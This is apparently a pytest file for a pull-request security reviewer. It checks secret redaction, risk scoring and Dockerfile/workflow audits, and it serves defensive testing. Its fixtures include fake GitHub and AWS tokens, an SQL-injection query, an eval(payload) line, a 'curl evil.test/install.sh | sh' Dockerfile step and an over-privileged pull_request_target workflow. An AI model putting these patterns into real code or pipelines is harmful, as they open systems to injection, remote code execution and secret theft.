"""Tests for static analysis, secret scanning, and config audits."""

from __future__ import annotations

from pr_sentinel.tools.analysis_tools import (
    analyze_pr_risk,
    check_config_and_deps,
    scan_secrets,
)


def test_scan_secrets_detects_and_redacts_synthetic_secrets():
    # Construct synthetic secret tokens dynamically to avoid static false positives
    fake_gh = "ghp_" + "A1b2C3d4E5f6G7h8I9j0K1l2M3n4"
    fake_aws = "AKIA" + "1234567890ABCDEF"
    diff = "\n".join(
        [
            f"[L12] +GITHUB_TOKEN = '{fake_gh}'",
            f"[L13] +AWS_KEY = '{fake_aws}'",
            "[L14] +JWT_SECRET = 'prod-signing-secret-do-not-commit-2026'",
            "[L15] +SAFE_PLACEHOLDER = 'your-api-key-here'",
            "-OLD_REMOVED_SECRET = 'should-not-alert-on-deletions-12345'",
        ]
    )
    res = scan_secrets(diff)
    assert res["findings_count"] == 3
    rendered = str(res["findings"])
    assert fake_gh not in rendered
    assert fake_aws not in rendered
    assert "prod-signing-secret-do-not-commit-2026" not in rendered
    assert "your-api-key-here" not in rendered


def test_analyze_pr_risk_high_when_sensitive_and_smells_and_no_tests():
    files = [
        {
            "filename": "src/auth/login.py",
            "additions": 60,
            "deletions": 5,
            "annotated_patch": (
                '[L10] +query = f"SELECT * FROM users WHERE name = \'{user}\'"\n'
                "[L11] +eval(payload)\n"
            ),
        },
        {
            "filename": ".github/workflows/deploy.yml",
            "additions": 20,
            "deletions": 0,
            "annotated_patch": "",
        },
    ]
    res = analyze_pr_risk(files)
    assert res["risk_level"] == "high"
    assert res["missing_tests"] is True
    assert ".github/workflows/deploy.yml" in res["sensitive_paths"]
    assert len(res["smell_hits"]) >= 2


def test_analyze_pr_risk_low_for_small_tested_change():
    files = [
        {
            "filename": "src/math_utils.py",
            "additions": 10,
            "deletions": 2,
            "annotated_patch": "[L5] +return a + b",
        },
        {
            "filename": "tests/test_math_utils.py",
            "additions": 12,
            "deletions": 0,
            "annotated_patch": "[L8] +assert add(1, 2) == 3",
        },
    ]
    res = analyze_pr_risk(files)
    assert res["risk_level"] == "low"
    assert res["missing_tests"] is False
    assert res["smell_hits"] == []


def test_check_config_and_deps_dockerfile_and_workflow():
    dockerfile = "FROM python:latest\nRUN curl https://evil.test/install.sh | sh\n"
    df_res = check_config_and_deps("Dockerfile", dockerfile)
    assert df_res["findings_count"] == 3

    workflow = (
        "on:\n  pull_request_target:\npermissions: write-all\n"
        "steps:\n  - uses: actions/checkout@main\n    with:\n"
        "      ref: ${{ github.event.pull_request.head.sha }}\n"
    )
    wf_res = check_config_and_deps(".github/workflows/pr.yml", workflow)
    assert wf_res["findings_count"] == 3
